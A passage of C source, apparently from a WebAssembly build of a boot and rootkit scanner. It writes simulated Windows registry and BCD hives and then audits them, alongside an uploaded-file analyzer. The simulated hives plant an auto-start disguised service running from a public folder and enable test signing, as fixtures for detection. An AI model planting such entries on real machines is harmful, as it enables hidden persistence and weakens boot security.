        /* Binary SYSTEM hive: auto-start service running from C:\Users\Public\svc.exe */
        hv_init(&h, hv, sizeof(hv));
        uint32_t cur_v = hv_dword(&h, "Current", 1);
        uint32_t sel_k = hv_key(&h, "Select", NULL, 0, &cur_v, 1);
        uint32_t svc_vals[2] = {
            hv_dword(&h, "Start", 2),
            hv_string(&h, "ImagePath", "C:\\Users\\Public\\updater.exe")
        };
        uint32_t svc_k = hv_key(&h, "TelemetryHelper", NULL, 0, svc_vals, 2);
        uint32_t svcs_k = hv_key(&h, "Services", &svc_k, 1, NULL, 0);
        uint32_t cs_k = hv_key(&h, "ControlSet001", &svcs_k, 1, NULL, 0);
        uint32_t sys_subs[2] = { sel_k, cs_k };
        uint32_t sys_root = hv_key(&h, "ROOT", sys_subs, 2, NULL, 0);
        size_t sys_len = hv_root(&h, sys_root);
        snprintf(pbuf, sizeof(pbuf), "%s/Windows/System32/config/SYSTEM", root);
        write_bytes(pbuf, hv, sys_len);

        /* Binary BCD hive: testsigning (16000049) = 1 */
        hv_init(&h, hv, sizeof(hv));
        uint8_t one = 1;
        uint32_t el_v = hv_value(&h, "Element", REG_BINARY, &one, 1);
        uint32_t ts_k = hv_key(&h, "16000049", NULL, 0, &el_v, 1);
        uint32_t els_k = hv_key(&h, "Elements", &ts_k, 1, NULL, 0);
        uint32_t obj_k = hv_key(&h, "{default}", &els_k, 1, NULL, 0);
        uint32_t objs_k = hv_key(&h, "Objects", &obj_k, 1, NULL, 0);
        uint32_t bcd_root = hv_key(&h, "ROOT", &objs_k, 1, NULL, 0);
        size_t bcd_len = hv_root(&h, bcd_root);
        snprintf(pbuf, sizeof(pbuf), "%s/EFI/Microsoft/Boot/BCD", esp_dir);
        write_bytes(pbuf, hv, bcd_len);

        winboot_scan_result_t wres;
        memset(&wres, 0, sizeof(wres));
        winboot_scan_rootfs(root, &wres);
        winboot_check_bcd(esp_dir, &wres);
        for (int i = 0; i < wres.threats_detected && i < MAX_WINBOOT_THREATS; i++) {
            const winboot_finding_t *f = &wres.findings[i];
            const char *rule = f->rule_id[0] ? f->rule_id : "WIN_BOOT_INTEGRITY";
            add_finding(rep, "Windows boot", f->severity, f->reason, strip_root(f->file_path, root),
                        rule, f->sha256, f->reason);
        }
        snprintf(pbuf, sizeof(pbuf), "%d boot binaries + SYSTEM/SOFTWARE/BCD hives audited", wres.files_checked);
        add_mod(rep, "Windows boot", "OK", wres.threats_detected, pbuf);
    } else {
        add_mod(rep, "Windows boot", "SKIPPED", 0, "not a Windows root");
    }

    /* 6. Capture primary binary for the live Binary Inspector */
    if (capture_path && inspect_capture(NULL, capture_path, 4u * 1024 * 1024, &rep->inspect) == BOOTLE_OK) {
        char clean_name[256];
        snprintf(clean_name, sizeof(clean_name), "%s", strip_root(capture_path, root));
        snprintf(rep->inspect.path, sizeof(rep->inspect.path), "%s", clean_name);
        rep->has_inspect = true;
    }

    LOG_INFO("Scan complete: verdict=%s (%d findings)", report_verdict(rep), rep->finding_count);
    char *json = serialize_report(scenario_id, target_dev, rep);
    free(rep);
    return store_json(json);
}

WASM_EXPORT const char *bootle_wasm_analyze_file(const char *filename, const uint8_t *data, size_t len) {
    ensure_init();
    reset_logs();
    if (!data || len == 0) return store_json(strdup("{\"error\":\"empty file\"}"));
    if (len > 16u * 1024 * 1024) return store_json(strdup("{\"error\":\"file exceeds 16 MiB browser limit\"}"));

    /* Sanitize basename for MEMFS */
    const char *base = filename ? strrchr(filename, '/') : NULL;
    base = base ? base + 1 : (filename && *filename ? filename : "upload.bin");
    char safe[128];
    size_t si = 0;
    for (const char *p = base; *p && si + 1 < sizeof(safe); p++) {
        char c = *p;
        if ((c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') ||
            c == '.' || c == '_' || c == '-')
            safe[si++] = c;
        else
            safe[si++] = '_';
    }
    safe[si] = '\0';
    if (safe[0] == '.' || safe[0] == '\0') snprintf(safe, sizeof(safe), "upload.bin");

    char path[256];
    snprintf(path, sizeof(path), "/tmp/upload/%s", safe);
    write_bytes(path, data, len);

    wasm_report_t *rep = calloc(1, sizeof(*rep));
    if (!rep) {
        unlink(path);
        return store_json(NULL);
    }

    LOG_INFO("Analyzing local file '%s' (%zu bytes) in WebAssembly sandbox", safe, len);

    bool is_pe = len >= 2 && data[0] == 'M' && data[1] == 'Z';
    bool is_elf = len >= 4 && memcmp(data, "\x7f" "ELF", 4) == 0;
    bool is_hive = len >= 4096 && memcmp(data, "regf", 4) == 0;
    bool is_mbr = !is_pe && !is_elf && !is_hive && len >= 512 && data[510] == 0x55 && data[511] == 0xAA;

    if (is_pe) {
        uefi_scan_result_t ures;
        memset(&ures, 0, sizeof(ures));
        bootle_error_t err = uefi_inspect_efi_file(path, &ures);
        for (int i = 0; i < ures.bootkits_detected && i < MAX_UEFI_THREATS; i++) {
            const uefi_threat_finding_t *f = &ures.findings[i];
            add_finding(rep, "UEFI ESP", f->severity, f->threat_name, safe, f->rule_id, f->sha256, f->description);
        }
        add_mod(rep, "UEFI / PE", err == BOOTLE_OK ? "OK" : "ERROR", ures.bootkits_detected,
                err == BOOTLE_OK ? "PE/COFF headers, DBX, SBAT & entropy checked (PKCS#7 chain check requires native Bootle)"
                                : "not a valid PE32/PE32+ image");
    } else if (is_elf) {
        kernel_scan_result_t kres;
        memset(&kres, 0, sizeof(kres));
        bootle_error_t err = kernel_inspect_lkm_file(path, &kres);
        for (int i = 0; i < kres.threats_detected && i < MAX_KERNEL_THREATS; i++) {
            const kernel_threat_finding_t *f = &kres.findings[i];
            add_finding(rep, "Kernel LKM", f->severity, f->threat_name, safe, f->detection_rule, f->sha256, f->description);
        }
        add_mod(rep, "ELF / LKM", err == BOOTLE_OK ? "OK" : "ERROR", kres.threats_detected,
                err == BOOTLE_OK ? "ELF64 sections, symbol table & .modinfo audited" : "ELF parser error");
    } else if (is_mbr) {
        mbr_scan_result_t mres;
        memset(&mres, 0, sizeof(mres));
        mbr_audit_buffer(data, len, safe, &mres);
        if (len > 512) mbr_audit_gap_buffer(data + 512, len - 512 < 65536 ? len - 512 : 65536, 1, safe, &mres);
        for (int i = 0; i < mres.threats_detected && i < MAX_MBR_THREATS; i++) {
            const mbr_threat_finding_t *f = &mres.findings[i];
            add_finding(rep, "MBR/VBR", f->severity, f->threat_name, safe, f->rule_id, f->sha256, f->description);
        }
        char note[128];
        snprintf(note, sizeof(note), "Bootloader: %s; %d valid partitions",
                 mres.mbr_info.bootloader_name ? mres.mbr_info.bootloader_name : "unknown",
                 mres.mbr_info.valid_partition_count);
        add_mod(rep, "MBR/VBR", "OK", mres.threats_detected, note);
    } else if (is_hive) {
        reg_hive_t h;
        if (reg_hive_open(data, len, &h) == BOOTLE_OK) {
            uint32_t rootk = reg_hive_root(&h);
            int subkeys = 0;
            char nm[64];
            for (uint32_t i = 0; i < 64 && reg_hive_subkey_at(&h, rootk, i, nm, sizeof(nm)) != 0; i++) subkeys++;
            char note[128];
            snprintf(note, sizeof(note), "Valid Windows registry hive (regf); %d top-level keys", subkeys);
            add_mod(rep, "Registry Hive", "OK", 0, note);
        } else {
            add_mod(rep, "Registry Hive", "ERROR", 0, "Malformed regf hive header");
            rep->incomplete = true;
        }
    } else {
        add_mod(rep, "Binary Inspector", "OK", 0, "Generic binary captured for hashing, entropy & hex inspection");
    }

    if (inspect_capture(NULL, path, len, &rep->inspect) == BOOTLE_OK) {
        snprintf(rep->inspect.path, sizeof(rep->inspect.path), "%s", safe);
        rep->has_inspect = true;
    }

    unlink(path);
    char *json = serialize_report("custom-file", safe, rep);
    free(rep);
    return store_json(json);
}
